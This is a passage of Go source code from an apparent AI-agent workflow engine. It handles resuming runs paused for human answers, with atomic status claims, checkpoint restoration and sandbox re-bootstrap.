		if err := e.claimPause(ctx, r, &persisted, nil); err != nil {
			return err
		}
	}

	if err := e.restampWorkflowSource(ctx, r); err != nil {
		return err
	}
	outputs := copyOutputs(persisted.Outputs)
	if outputs == nil {
		outputs = make(map[string]map[string]any)
	}
	artifactVersions := cloneMap(persisted.ArtifactVersions)
	if artifactVersions == nil {
		artifactVersions = make(map[string]int)
	}
	artifactState = cloneResumeArtifactState(artifactState)
	artifactRevisions := artifactState.revisions
	rs, sandboxCleanup, err := e.resumeRebuildState(ctx, r, &persisted, outputs, artifactVersions, artifactRevisions, artifactState.owners, artifactState.artifacts)
	if err != nil {
		return err
	}
	defer sandboxCleanup()
	rs.ctx = ctx

	loopErr := e.execLoop(ctx, rs, persisted.Parallel.RouterNodeID)
	e.evictRunSessions(runID, loopErr)
	if wtCtx := e.reconstructWorktreeContext(r); wtCtx != nil {
		e.finalizeOnExit(ctx, runID, wtCtx, nil, loopErr)
	}
	return loopErr
}

func cloneResumeInputs(src map[string]any) map[string]any {
	if src == nil {
		return nil
	}
	dst := make(map[string]any, len(src))
	for key, value := range src {
		dst[key] = value
	}
	return dst
}

// recordHumanAnswers loads the pending interaction (falling back to the
// checkpoint's embedded questions if the on-disk file is missing), stamps
// the operator's answers + AnsweredAt, writes the interaction back, and
// emits human_answers_recorded. Shared resumeFromPause helper.
// recordHumanAnswers records the caller's answers on the pause
// interaction and returns the EFFECTIVE answer map the pause path must
// seed the human node with: the caller's map when one was supplied,
// otherwise the answers already stored on the interaction. A resume that
// records answers and then fails before the claim (materializeHumanArtifact,
// the sandbox start) leaves them parked on disk with the run still
// paused_waiting_human; a retry that ships none must continue on the
// operator's recorded decision, not cross the gate on an empty seed
// (Rcc9dd7).
func (e *Engine) recordHumanAnswers(ctx context.Context, r *store.Run, cp *store.Checkpoint, answers map[string]any) (map[string]any, error) {
	runID := r.ID
	interaction, err := e.loadPauseInteraction(ctx, r, cp)
	if err != nil {
		return nil, err
	}
	// Preserve prior answers when the current resume passes none: a
	// recovery-pause resume of a failed run whose previous attempt had
	// already recorded answers (the sandbox-start failure of #1435, for
	// instance — recordHumanAnswers ran before startSandbox blew up)
	// must not silently wipe them by writing an empty answers map on
	// top. Empty here means "no new answers supplied"; a caller that
	// wants to overwrite ships the new map explicitly. The stored map is
	// what the caller seeds with — see the return contract above.
	if len(answers) == 0 && (len(interaction.Answers) > 0 || (r.ResumePauseHandoff != nil && interaction.AnsweredAt != nil)) {
		return cloneResumeInputs(interaction.Answers), nil
	}
	now := time.Now().UTC()
	interaction.AnsweredAt = &now
	interaction.Answers = answers
	if err := e.store.WriteInteraction(ctx, interaction); err != nil {
		return nil, fmt.Errorf("runtime: write answered interaction: %w", err)
	}
	return answers, e.emit(ctx, runID, store.EventHumanAnswersRecorded, cp.NodeID, answersEventData(e.scrubForEvent, cp.InteractionID, answers))
}

// loadPauseInteraction is the interaction a pause path records its answers
// on: the stored one, or — the file gone — one rebuilt from the questions the
// checkpoint embeds. Neither is a refusal, before anything is written.
func (e *Engine) loadPauseInteraction(ctx context.Context, r *store.Run, cp *store.Checkpoint) (*store.Interaction, error) {
	interaction, err := e.store.LoadInteraction(ctx, r.ID, cp.InteractionID)
	if err == nil {
		return interaction, nil
	}
	if cp.InteractionQuestions == nil {
		return nil, fmt.Errorf("runtime: load interaction for resume: %w", err)
	}
	return &store.Interaction{
		ID:          cp.InteractionID,
		RunID:       r.ID,
		NodeID:      cp.NodeID,
		RequestedAt: r.UpdatedAt,
		Questions:   cp.InteractionQuestions,
	}, nil
}

// refuseMissingHumanNode is the refusal of a pause whose human node the
// resumed workflow no longer has (materializeHumanArtifact's).
func (e *Engine) refuseMissingHumanNode(humanNodeID string) error {
	if _, ok := e.workflow.Nodes[humanNodeID]; ok {
		return nil
	}
	return &RuntimeError{Code: ErrCodeNodeNotFound, NodeID: humanNodeID, Message: fmt.Sprintf("runtime: human node %q not found in workflow", humanNodeID)}
}

// materializeHumanArtifact persists the human node's answers as a versioned
// artifact (when the node has a publish key), emits node_finished, and
// returns the bumped artifactVersions map. Initializes a fresh map when the
// checkpoint deserialised with a nil/omitted versions field. The
// artifact_written emit is best-effort: the artifact is durably written, so
// emit failures are logged rather than propagated to keep the resume path
// from aborting on observability hiccups.
func (e *Engine) materializeHumanArtifact(ctx context.Context, runID, humanNodeID string, answers map[string]any, artifactVersions map[string]int, outputs, artifacts map[string]map[string]any, artifactRevisions map[string]store.ArtifactRevisionRef, cp *store.Checkpoint) (map[string]int, error) {
	if err := e.refuseMissingHumanNode(humanNodeID); err != nil {
		return nil, err
	}
	humanNode := e.workflow.Nodes[humanNodeID]
	if artifactVersions == nil {
		artifactVersions = make(map[string]int)
	}
	if artifactRevisions == nil {
		artifactRevisions = make(map[string]store.ArtifactRevisionRef)
	}
	if cp == nil {
		cp = &store.Checkpoint{}
	}
	// The contract is computed from a state built BY HAND here, and the
	// artifact refs it records now depend on how the settled floor RESOLVES
	// — a conflict between two alternatives is decided on values, not on
	// edge identities alone. So this state has to carry the same namespaces
	// the node's input was built from, or the two callers of
	// settledFloorMappings hand it different worlds and it answers them
	// differently: two mappings disagreeing only through `{{vars.x}}` would
	// read nil == nil here, agree, and record as REQUIRED an artifact the
	// collector never consumed — which a later resume can refuse over.
	// Sharing a function is not sharing an answer; both callers now read the
	// same checkpoint.
	contractState := &runState{
		outputs: outputs, artifacts: artifacts, artifactVersions: artifactVersions,
		artifactRevisions:  artifactRevisions,
		selectedIncoming:   cloneIncoming(cp.SelectedIncoming),
		settledIncoming:    cloneIncoming(cp.SettledIncoming),
		vars:               cp.Vars,
		loopCounters:       cp.LoopCounters,
		loopPreviousOutput: cp.LoopPreviousOutput,
		loopCurrentOutput:  cp.LoopCurrentOutput,
	}
	if pub := nodePublish(humanNode); pub != "" {
		version := artifactVersions[humanNodeID]
		artifact := &store.Artifact{
			RunID:    runID,
			NodeID:   humanNodeID,
			Version:  version,
			Data:     answers,
			Contract: e.artifactContractFor(humanNodeID, humanNode, version, contractState),
		}
		if err := e.store.WriteArtifact(ctx, artifact); err != nil {
			return nil, fmt.Errorf("runtime: write human artifact: %w", err)
		}
		artifactVersions[humanNodeID] = version + 1
		artifacts[pub] = answers
		artifactRevisions[pub] = store.ArtifactRevisionRef{NodeID: humanNodeID, Version: version, ContractLogicalRef: pub}
		// The artifact itself is durably written; the event is
		// observational. Best-effort emit — log the failure so the
		// observability gap is visible rather than swallowing it
		// entirely on the resume path.
		if err := e.emit(ctx, runID, store.EventArtifactWritten, humanNodeID, map[string]any{
			"publish": pub,
			"version": version,
		}); err != nil && e.logger != nil {
			e.logger.Warn("runtime: resume: failed to emit artifact_written for human node %q version %d: %v", humanNodeID, version, err)
		}
	}

	// Mark the paused node as finished — by its answer, on the engine: an
	// agent that paused through ask_user does not run again in a sandbox
	// here, so this finish does not age the run's scratch bank.
	if err := e.emit(ctx, runID, store.EventNodeFinished, humanNodeID, map[string]any{nodeFinishedAnswered: true}); err != nil {
		return nil, err
	}
	return artifactVersions, nil
}

// claimsFirst reports that the pause path claims the run before it writes
// anything: a delivery's resume (WithQueuedAttempt), and any queued run.
// Every write of the path — the answers, the gate's artifact, its node's
// finish, a branch's consumed answer — then lands only for the attempt that
// holds the run, and the run never passes back through paused_waiting_human,
// where a plain resume would queue a newer attempt under those writes. A
// correction entry, a durable handoff or a quota restatement also needs the
// claim before any answer is recorded. Other in-process resumes keep the
// path's order: their writes, then their claim.
func (e *Engine) claimsFirst(r *store.Run) bool {
	return e.correctionProtocolCapable() || r.ResumePauseHandoff != nil || r.Status == store.RunStatusQueued ||
		!e.queuedAttempt.IsZero() || !e.resumeCodemodeQueuedAt.IsZero() || e.resumeCodemodeQuota != (store.CodemodeScratchLimits{}) ||
		// A claim guard judges the status the run is read in: a path that
		// wrote first would move it (failed_resumable to
		// paused_waiting_human) before the guard sees it.
		e.resumeClaimGuard != nil
}

// claimPause is the claim of every pause path. Claiming first
// (claimsFirst), it claims from the very status the run was read in — a
// queued run for this delivery's attempt only — never from one the run
// moved to since; after its writes, from paused_waiting_human.
func (e *Engine) claimPause(ctx context.Context, r *store.Run, cp *store.Checkpoint, data map[string]any) error {
	if e.claimsFirst(r) {
		return e.claimForResume(ctx, r, cp, data, r.Status)
	}
	return e.claimForResume(ctx, r, cp, data, store.RunStatusPausedWaitingHuman)
}

// claimForResume atomically claims a run for resume via a compare-and-set
// on the run status, consumes the pause pointer, then emits run_resumed
// carrying data — the recovery-pause resume stamps {resumed_from,
// restart_node, recovery_code} the way the failure path stamps
// {resumed_from, restart_node}, so the trace names the retry; nil data
// keeps the plain human-pause shape. Returns a clear error when the CAS
// rejects the transition — typically a second concurrent resume racing the
// first, which we refuse rather than spawn a duplicate execution clobbering
// run.json. Through claimPause, the single choke point for BOTH human-pause
// resume paths (single-shot answers and the review gate) — a claim without
// the consumption reopens the stale-pointer window on that path alone.
// Every claim accepts `queued` besides the statuses it names: the cloud
// publisher flips the run to queued before the message reaches a runner;
// the CAS still serializes concurrent claims. The failed-resumable path
// claims via claimForFailureResume because it carries resume-data on the
// emit (its checkpoint holds no pause pointer: failure boundaries never set
// one, and a pause's pointer was consumed by the resume that used it).
func (e *Engine) claimForResume(ctx context.Context, r *store.Run, cp *store.Checkpoint, data map[string]any, allowed ...store.RunStatus) error {
	if e.expectedResumeStatus != "" {
		if e.expectedResumeStatus == store.RunStatusCancelled {
			return fmt.Errorf("runtime: durable resume refuses cancelled run %q", r.ID)
		}
		allowed = []store.RunStatus{e.expectedResumeStatus}
	} else if !slices.Contains(allowed, store.RunStatusQueued) {
		allowed = append(slices.Clone(allowed), store.RunStatusQueued)
	}
	claimed, claimErr := e.casResumeClaim(ctx, r, allowed, e.pauseHandoffForClaim(r, cp))
	if claimErr != nil {
		return fmt.Errorf("runtime: claim run for resume: %w", claimErr)
	}
	if !claimed {
		return e.lostQueuedMove(ctx, r.ID, fmt.Errorf("runtime: run %q is already being executed (status no longer paused); refusing duplicate resume", r.ID))
	}
	if r.ResumePauseHandoff != nil {
		e.activeResumePauseHandoff = r.ResumePauseHandoff.ID
	} else {
		e.consumePausePointer(ctx, r, cp)
	}
	cause := answerCause(cp)
	if from, _ := data["resumed_from"].(string); from == "recovery_pause" {
		cause = store.AttemptCause{Kind: store.AttemptResumedAfterFailure, NodeID: cause.NodeID, PausedAt: cause.PausedAt}
	}
	return e.markResumed(ctx, r.ID, data, cause)
}

// casResumeClaim is the compare-and-set of every resume claim: running from
// one of allowed. With a queued attempt (WithQueuedAttempt) a queued run is
// claimed only for that attempt, in the same atomic write — a run queued
// again since the delivery was published is not this engine's — while the
// other statuses allowed are claimed as always. A run read queued is
// claimed with queued alone allowed (claimPause, claimForFailureResume): a
// cancel or a sweep that moved it since is not undone by its claim.
func (e *Engine) casResumeClaim(ctx context.Context, run *store.Run, allowed []store.RunStatus, handoff ...*store.ResumePauseHandoff) (bool, error) {
	var pending *store.ResumePauseHandoff
	if len(handoff) != 0 {
		pending = handoff[0]
	}
	if err := e.supersededBy(run); err != nil {
		return false, err
	}
	if e.resumeClaimGuard != nil {
		if err := e.resumeClaimGuard(ctx, run); err != nil {
			return false, err
		}
	}
	quota := e.resumeCodemodeQuota
	if run.ResumePauseHandoff != nil && quota == (store.CodemodeScratchLimits{}) {
		return e.casSpecializedResumeClaim(ctx, run, allowed, func(claimCtx context.Context, current *store.Run) (bool, error) {
			return e.reclaimResumePauseHandoff(claimCtx, current, pending)
		})
	}
	if quota != (store.CodemodeScratchLimits{}) || !e.resumeCodemodeQueuedAt.IsZero() {
		return e.casSpecializedResumeClaim(ctx, run, allowed, func(claimCtx context.Context, current *store.Run) (bool, error) {
			if quota != (store.CodemodeScratchLimits{}) && (current.Status == store.RunStatusQueued) != !e.resumeCodemodeQueuedAt.IsZero() {
				return false, nil
			}
			claim := store.CodemodeQuotaResumeClaim{
				ExpectedStatus: current.Status, ExpectedVersion: current.CASVersion,
				QueuedAt: e.resumeCodemodeQueuedAt, PauseHandoff: pending,
			}
			claimed, err := e.claimWithCodemodeQuota(claimCtx, current, claim, quota)
			if claimed && err == nil {
				e.resumeCodemodeQuota = store.CodemodeScratchLimits{}
				if pending != nil {
					current.ResumePauseHandoff = pending
				}
			}
			return claimed, err
		})
	}
	runID := run.ID
	if e.correctionProtocolCapable() {
		return e.acquireResumeEntry(ctx, runID, allowed)
	}
	if e.queuedAttempt.IsZero() || !slices.Contains(allowed, store.RunStatusQueued) {
		return e.store.UpdateRunStatusIf(ctx, runID, store.RunStatusRunning, "", allowed)
	}
	claimer := store.AsQueuedAttemptClaimer(e.store)
	if claimer == nil {
		return false, errors.New("this store cannot claim a queued run for one attempt")
	}
	if claimed, err := claimer.ClaimQueuedRunIfAttempt(ctx, runID, e.queuedAttempt); err != nil || claimed {
		return claimed, err
	}
	others := slices.DeleteFunc(slices.Clone(allowed), func(s store.RunStatus) bool { return s == store.RunStatusQueued })
	if len(others) == 0 {
		return false, nil
	}
	return e.store.UpdateRunStatusIf(ctx, runID, store.RunStatusRunning, "", others)
}

// casSpecializedResumeClaim gives the quota and handoff CAS the entry's
// execution fence. The CAS publishes the exact epoch that this invocation
// retains; a later load only verifies that grant, never supplies one.
func (e *Engine) casSpecializedResumeClaim(ctx context.Context, run *store.Run, allowed []store.RunStatus, claim func(context.Context, *store.Run) (bool, error)) (bool, error) {
	if !slices.Contains(allowed, run.Status) {
		return false, nil
	}
	if !e.correctionProtocolCapable() {
		return claim(ctx, run)
	}
	entry, _ := ctx.Value(correctionEntryKey{}).(*correctionEntry)
	if entry == nil {
		return false, errors.New("output correction: missing resume entry")
	}
	expected, err := entry.expected(run, e.queuedAttempt)
	if err != nil {
		return false, err
	}
	ledger := store.AsObservedExecutionStore(e.store)
	if ledger == nil {
		return false, errors.New("output correction: incomplete execution store")
	}
	a := store.RunExecutionAuthority{RunID: run.ID, Epoch: store.NewExecutionEpoch()}
	claimCtx := store.WithResumeExecutionClaim(ctx, store.ResumeExecutionClaim{ExpectedEpoch: expected.Epoch, NextEpoch: a.Epoch})
	claimed, err := claim(claimCtx, run)
	if !claimed || err != nil {
		return claimed, err
	}
	if err := entry.acquired(&correctionExecution{runs: e.store, ledger: ledger, authority: a}); err != nil {
		return false, err
	}
	_, fresh, err := store.LoadRunWithValueFormat(ctx, e.store, run.ID)
	if err != nil {
		return false, err
	}
	if !a.Matches(fresh) {
		return false, errCorrectionOwnershipLost
	}
	if err := e.prepareCorrectionAccounting(ctx, fresh); err != nil {
		return false, err
	}
	if fresh.Checkpoint != nil {
		if run.Checkpoint == nil {
			run.Checkpoint = fresh.Checkpoint
		} else {
			copyCorrectionAccountingFields(run.Checkpoint, fresh.Checkpoint)
		}
	}
	return true, nil
}

// supersededBy is ErrResumeSuperseded for a queued run whose attempt is
// newer than the one this engine's delivery was published for
// (WithQueuedAttempt), nil otherwise.
func (e *Engine) supersededBy(r *store.Run) error {
	if r != nil && !e.resumeCodemodeQueuedAt.IsZero() && (r.QueuedAt == nil || !r.QueuedAt.Equal(e.resumeCodemodeQueuedAt)) {
		return fmt.Errorf("%w: run %q no longer has this quota publication's queued marker", ErrResumeSuperseded, r.ID)
	}
	if e.queuedAttempt.IsZero() || r == nil || r.Status != store.RunStatusQueued || r.QueuedAt == nil || !r.QueuedAt.After(e.queuedAttempt) {
		return nil
	}
	return fmt.Errorf("%w: run %q was queued at %s, this delivery was published at %s", ErrResumeSuperseded,
		r.ID, r.QueuedAt.UTC().Format(time.RFC3339Nano), e.queuedAttempt.UTC().Format(time.RFC3339Nano))
}

// lostQueuedMove is the error of a move out of queued that did not land:
// ErrResumeSuperseded when the run was queued again since the delivery was
// published, the caller's own error otherwise.
func (e *Engine) lostQueuedMove(ctx context.Context, runID string, otherwise error) error {
	if e.queuedAttempt.IsZero() {
		return otherwise
	}
	_, r, err := store.LoadRunWithValueFormat(ctx, e.store, runID)
	if err != nil {
		return errors.Join(otherwise, fmt.Errorf("re-reading the run to tell a newer attempt: %w", err))
	}
	if serr := e.supersededBy(r); serr != nil {
		return serr
	}
	return otherwise
}

// markResumed is the tail every resume claim shares once the CAS names
// this engine the owner: tell the caller the run is claimed
// (WithOnResumeClaimed), refresh the doc's effective-caps snapshot for
// the attempt about to run (the budget is re-resolved per attempt, and
// the platform ceiling is only known here — see stampEffectiveBudget),
// then emit run_resumed. One tail, so a second resume path cannot ship
// without the stamp the first one needs.
func (e *Engine) markResumed(ctx context.Context, runID string, data map[string]any, cause store.AttemptCause) error {
	if claimed := e.onResumeClaimed; claimed != nil {
		e.onResumeClaimed = nil
		claimed()
	}
	e.stampEffectiveBudget(ctx, runID)
	out := make(map[string]any, len(data)+2)
	for key, value := range data {
		out[key] = value
	}
	if e.resumeReceiptID != "" {
		out["receipt_id"] = e.resumeReceiptID
	}
	// The cause travels on the event, and into the attempt it opens
	// (recordAttempt): no reader rebuilds it from the stream (ADR-184).
	if e.resumeCause != "" {
		cause.Kind = e.resumeCause
	}
	if cause.Kind == store.AttemptResumedAfterFailure {
		// A failure's gap is not a pause's: nothing was waited for.
		cause.PausedAt = nil
	}
	cause.Warm = e.inPlace != nil
	causeData, err := attemptCauseData(cause)
	if err != nil {
		return err
	}
	out[resumeCauseKey] = causeData
	// The attempt's cause is the producer's, never the copy the event data
	// carries: that one is scrubbed on its way out (a node or interaction id
	// may hold a registered value), and a durable record keeps the real one.
	e.pendingAttemptCause = &cause
	defer func() { e.pendingAttemptCause = nil }()
	return e.emit(ctx, runID, store.EventRunResumed, "", e.inPlaceResumedData(out))
}

// resumeCauseKey is the run_resumed data key that carries the resume's
// store.AttemptCause.
const resumeCauseKey = "cause"

// answerCause is the cause of a resume a human answer drives at cp's gate.
// A parallel checkpoint is anchored on its router for the resume; the gate
// the human answers is its pending node (Checkpoint.PausedNodeID).
func answerCause(cp *store.Checkpoint) store.AttemptCause {
	c := store.AttemptCause{Kind: store.AttemptResumedAfterAnswer}
	if cp != nil {
		c.NodeID, c.InteractionID, c.PausedAt = cp.PausedNodeID(), cp.InteractionID, cp.PausedAt
	}
	return c
}

// failureResumeCause is the cause of a resume claimed from status: an
// operator's pause or cancel, or a failure. A run claimed queued was
// flipped there by its trigger, which names the cause (WithResumeCause);
// without one it reads as a failure resume.
func failureResumeCause(status store.RunStatus, cp *store.Checkpoint) store.AttemptCause {
	c := store.AttemptCause{Kind: store.AttemptResumedAfterFailure}
	if status.IsOperatorStopped() {
		c.Kind = store.AttemptOperatorResume
	}
	// A claim from an operator's pause or cancel closes a gap the pause
	// timed. A claim from queued carries none: the publisher moved the run
	// there, and markResumed completes the cause once the trigger's own
	// name is in.
	if cp != nil {
		c.PausedAt = cp.PausedAt
	}
	return c
}

// consumePausePointer clears the interaction evidence off the persisted
// checkpoint right after a resume claim. The checkpoint survives the
// running claim (ADR-095: a status transition never destroys it), so
// leaving the evidence in place would hand a STALE InteractionID to
// Resume's `queued` router after a later park (drain, orphan sweep): that
// re-entry would route back into the pause path and overwrite the
// operator's recorded answers with the retry's empty ones — silently
// crossing the human gate. With the pointer cleared, a park inside this
// window resumes through resumeFromFailure anchored on cp.NodeID: the
// gate re-pauses and re-asks, answers intact.
func (e *Engine) consumePausePointer(ctx context.Context, r *store.Run, cp *store.Checkpoint) {
	if cp == nil || (cp.InteractionID == "" && len(cp.InteractionQuestions) == 0) {
		return
	}
	e.saveClaimedCheckpoint(ctx, r, cp, fmt.Sprintf("could not clear the consumed pause pointer — a later park may replay interaction %q over the operator's answers", cp.InteractionID))
}

// saveClaimedCheckpoint persists cp on a run this engine has claimed, its
// pause pointer consumed, and aligns r with what is persisted — so a future
// SaveRun(r) on the path cannot resurrect the pointer. The caller's cp stays
// whole: the delegate-pause and review-gate paths still read its
// InteractionID in memory. One retry, then said with what the failure leaves
// (failure): aborting here would wedge a run already claimed running.
func (e *Engine) saveClaimedCheckpoint(ctx context.Context, r *store.Run, cp *store.Checkpoint, failure string) {
	consumed := *cp
	consumed.InteractionID = ""
	consumed.InteractionQuestions = nil
	consumed.RecoveryPause = false
	consumed.RecoveryCode = ""
	err := e.store.SaveCheckpoint(ctx, r.ID, &consumed)
	if err != nil {
		err = e.store.SaveCheckpoint(ctx, r.ID, &consumed)
	}
	if err != nil && e.logger != nil {
		e.logger.Error("resume %s: %s: %v", r.ID, failure, err)
	}
	r.Checkpoint = &consumed
}

// seedRepoRootForResume fills e.repoRoot from the run record when it has
// not been restored yet, through the same resolver restoreRunEnv applies
// later (runRepoRoot: the recorded baseline, else derived from the
// workspace). Callers that need a repo-aware answer BEFORE restoreRunEnv
// runs — the sandbox forecast behind attachmentPath — must call this
// first; it is a no-op once the value is set.
func (e *Engine) seedRepoRootForResume(r *store.Run) {
	if e == nil || e.repoRoot != "" || r == nil {
		return
	}
	e.repoRoot = runRepoRoot(r, e.workDir)
}

// resumeRebuildState restores the per-run environment, re-mirrors bundle
// skills, re-bootstraps the sandbox, and rebuilds the in-memory runState
// from the checkpoint. Shared by resumeFromPause and resumeReviewGate —
// both resume a paused run and must reconstruct identical execution state.
//
// Returns the runState plus a sandbox-cleanup func the caller MUST defer.
// On a sandbox-start failure it persists failed_resumable (PRESERVING the
// rich checkpoint so the next resume doesn't restart from entry) and
// returns the error with a nil runState and a no-op cleanup.
func (e *Engine) resumeRebuildState(ctx context.Context, r *store.Run, cp *store.Checkpoint, outputs map[string]map[string]any, artifactVersions map[string]int, artifactRevisions map[string]store.ArtifactRevisionRef, artifactOwners map[string]string, artifacts map[string]map[string]any) (*runState, func(), error) {
	runID := r.ID
	humanNodeID := cp.NodeID

	// Clone (not alias) the counter maps: the engine mutates them in place
	// during the resumed run, so aliasing r.Checkpoint's maps would race a
	// concurrent HTTP read of the run pointer. cloneMap(nil) returns nil,
	// so fall back to a fresh map — a nil map would crash selectEdgeRS the
	// first time it does `rs.loopCounters[X]++`.
	loopCounters := cloneMap(cp.LoopCounters)
	if loopCounters == nil {
		loopCounters = make(map[string]int)
	}
	roundRobinCounters := cloneMap(cp.RoundRobinCounters)
	if roundRobinCounters == nil {
		roundRobinCounters = make(map[string]int)
	}

	// Restore the per-run env (workDir + executor wiring) before the
	// runState is built so re-resolved vars use the right PROJECT_DIR.
	// See restoreRunEnv for the rationale; in particular cp.Vars is
	// NOT used as the source of truth — re-resolving from r.Inputs
	// ensures any post-launch engine fix (env-expansion, new var
	// defaults) applies on resume too.
	e.restoreRunEnv(ctx, r)

	// Re-mirror bundle skills on resume so a `.botz` upgrade between
	// the original launch and the resume picks up the new skill bodies
	// inside <workDir>/.claude/skills/. Without this, an agent inside
	// a resumed paused run reads the v0.1.0 skill content even though
	// the host has v0.2.0 — the marker file logic preserves any user
	// customisation. See F-RT-7.
	e.defaultWorkDir()
	// The mirror pass carries the workspace handle every write below goes
	// through — one open per sequence, LOCAL, never an Engine field (see
	// runPersistWorkspace). Opened from the run's trust.
	pass, perr := newMirrorPass(e.workDir, e.trust)
	if perr != nil {
		return nil, nil, fmt.Errorf("runtime: open workspace handle (resume): %w", perr)
	}
	defer pass.Close()
	ClearMirroredTierMarkers(e.workDir, pass, e.logger)
	ownedSkills, err := mirrorBundleSkills(e.workDir, e.bundle, pass, e.logger)
	if err != nil {
		return nil, nil, fmt.Errorf("runtime: bundle skills (resume): %w", err)
	}
	e.defaultWorkDir()
	ownedPluginSkills, pluginsComplete, err := mirrorPluginContributions(e.workDir, e.contributions, e.contributionsUnresolved, pass, e.logger)
	if err != nil {
		if e.logger != nil {
			e.logger.Warn("runtime: plugin contributions (resume): %v", err)
		}
		return nil, nil, fmt.Errorf("runtime: plugin contributions (resume): %w", err)
	}
	ownedSkills = append(ownedSkills, ownedPluginSkills...)
	injectedHooks, hooksComplete, hooksErr := mergePluginHooks(e.workDir, pass, e.logger)
	if hooksErr != nil && e.logger != nil {
		e.logger.Warn("runtime: plugin hooks (resume): %v", hooksErr)
	}
	e.pushInjectedHooks(injectedHooks)
	// Re-apply the preset's "## Focus" bias + skill hints on resume so a
	// paused run that resumes keeps running as the selected sous-bot. I/O
	// errors on the library mirror stay FATAL — same doctrine as launch:
	// a resume of a run whose DSL declares `skills: [x]` cannot silently
	// proceed without x.
	ownedLibrarySkills, libraryComplete, libraryErr := e.applyLibrarySkills(pass)
	if libraryErr != nil {
		return nil, nil, fmt.Errorf("runtime: library skills (resume): %w", libraryErr)
	}
	e.applyMirroredSkills(append(ownedSkills, ownedLibrarySkills...), pass)
	// Three preconditions gate the pruner on resume too (launch site has
	// the same rationale): I/O clean, plugin+hooks+library complete (the
	// hooks flag carries the `.claude` symlink veto, #2061), this is
	// NOT a child subbot (one its parent did not declare `isolated:` runs
	// in that parent's workspace; no child prunes either way).
	if pluginsComplete && hooksComplete && libraryComplete && e.parentRunID == "" {
		pruneWorkspaceMirror(e.workDir, pass, r.Worktree, e.logger)
	} else if e.logger != nil {
		e.logger.Debug("runtime: skipping orphan prune (pause resume) — child or incomplete mirror")
	}
	e.applyPresetFocus()

	// Re-bootstrap the sandbox container (see resumeFromFailure for the
	// rationale — same lifecycle issue applies here: the original Run()
	// deferred shutdown when it exited to pause, so e.sandbox is nil
	// on resume and tool nodes downstream of the human would fall back
	// to host execution).
	repoRoot := runRepoRoot(r, e.workDir)
	sandboxCleanup, sbErr := e.startSandbox(ctx, runID, repoRoot, resolveWorktreeGitDir(repoRoot, r.WorkDir), r.Inputs)
	if sbErr != nil {
		return nil, nil, e.parkResumeSandboxFailure(ctx, runID, r.Checkpoint, humanNodeID, sbErr)
	}
	// An adopted sandbox (ADR-183) still holds the scratch: nothing to restore.
	if !e.sandboxAdopted {
		if rsErr := e.restoreBankedScratch(ctx, runID); rsErr != nil {
			sandboxCleanup()
			return nil, nil, e.parkResumeSandboxFailure(ctx, runID, r.Checkpoint, humanNodeID, rsErr)
		}
	}
	e.recordPendingForsake(ctx, runID)

	e.resourcesReady()
	rs := e.newRunState(runID, r.Inputs)
	rs.ctx = ctx
	rs.codemodeState = e.bindCodemodeState(ctx, r)
	rs.vars = e.resolveVars(r.Inputs)
	// Attachments are otherwise loaded only by runInitState, on the LAUNCH
	// path — leaving {{attachments.<name>}} unresolvable for every node a
	// resumed run executes. That is fatal for a gate upload, which by
	// construction exists only after a resume, and silently degrades
	// launch-time attachments on any resumed run. Loaded here, after
	// startSandbox, so attachmentPath reads the settled sandbox state.
	rs.attachments = e.loadAttachmentInfos(ctx, runID)
	rs.outputs = outputs
	rs.artifactRevisions = artifactRevisions
	rs.artifactOwners = artifactOwners
	rs.artifacts = artifacts
	rs.loopCounters = loopCounters
	rs.roundRobinCounters = roundRobinCounters
	rs.artifactVersions = artifactVersions
	rs.nodeAttempts = restoreNodeAttempts(cp.NodeAttempts)
	rs.nodeFailureStreaks = restoreNodeFailureStreaks(cp.NodeFailureStreaks)
	rs.nodeSessions = cloneNodeSessions(cp.NodeSessions)
	if rs.nodeSessions == nil {
		rs.nodeSessions = make(map[string]store.NodeSessionSlot)
	}
	rs.sessionLedger = restoreSessionLedger(cp.SessionLedger)
	rs.pauseSessionRef = cp.BackendSessionStateRef
	if cp.Parallel != nil {
		rs.parallel = newParallelExecutionState(cp.Parallel)
	}
	restoreLoopSnapshots(rs, cp)
	if err := e.restoreCheckpointBudget(rs, cp); err != nil {
		// The sandbox this resume started, or adopted (ADR-183), goes down
		// with it: nobody else will tear it down.
		sandboxCleanup()
		return nil, nil, err
	}
	restoreSelectedIncoming(rs, cp)
	restoreRunEvents(rs, cp)
	// Do not EvictRun here: pause-resume must keep in-process claw
	// message history (evictRunSessions already skips ErrRunPaused).
	// Re-apply live-steering grants (bump_loop / raise_budget) persisted
	// on the run record, so a bumped ceiling survives the resume.
	e.applySteeringState(rs, r)

	// Push the freshly-resolved vars into the executor so substitutions
	// in tool commands and prompt templates see the same map the engine
	// just built — and, with them, the scratch read roots THIS resume's
	// startSandbox just pinned: a banked-and-restored scratch (ADR-106)
	// must stay readable by the resumed node's agents (#2650, #2869).
	e.pushExecutorVars(ctx, runID, rs.vars)

	// This runState came from a RESUME, so its first workspace boundary
	// closes the window in which the run was stopped. An empty
	// lastWorkspaceSnapshot is NOT proof of that on its own: two mid-run
	// paths clear it too (after every special dispatch, and after a
	// failed capture), and with a colliding loop-iteration label either
	// would otherwise mint a spurious `resume:` boundary and launder real
	// production out of a rewind's scope.
	rs.resumed = true

	return rs, sandboxCleanup, nil
}

// parkResumeSandboxFailure records a sandbox-start failure met on a
// resume arm — the one place both arms (pause, failure) write it, so a
// resumed run's park cannot drift from a launched run's.
//
// The run stays RESUMABLE whatever the cause: a stale container, a
// docker hiccup, an image-pull race clear from the operator's side, and
// a terminal `failed` would force a fresh launch that loses every
// committed node. The rich checkpoint is PRESERVED (outputs, loop
// counters, artifact versions) — a NodeID-only stub would wipe
// everything the bot accumulated and restart the next resume from the
// entry; fallbackNode only serves a run that never earned one.
//
// The cause is TYPED through the classification the launch path uses
// (setupFailureStatus), so the runner's retry lane reads a resumed run
// exactly as a launched one: a sandbox phase timeout lands as
// SANDBOX_SETUP_TIMEOUT (a redelivery to a fresh pod routinely clears
// the stall), a pod the cluster had no room for as SANDBOX_CAPACITY, a
// drain as INTERRUPTED. An operator cancel is honoured as
// `cancelled` with the checkpoint kept — the same CAS shape the node
// loop uses, so a reason the publisher already recorded is never
// overwritten. Every write is loud on failure: a park that does not
// land leaves the run `running` until the orphan reconcile catches it,
// and that must be said, not swallowed.
//
// The writes ride a DETACHED, bounded context: on the cancel and drain
// arms the run ctx is the very ctx that was just cancelled, and a store
// that honours it (Mongo) would refuse every write — the run would read
// `running` forever with the park logged as "context canceled". Same
// convention as the node loop's handleContextDoneWithCheckpoint and the
// launch path's markFailedBestEffort.
//
// The returned error is what the runner classifies, so it carries the
// same sentinel the status carries — ErrRunCancelled for an operator
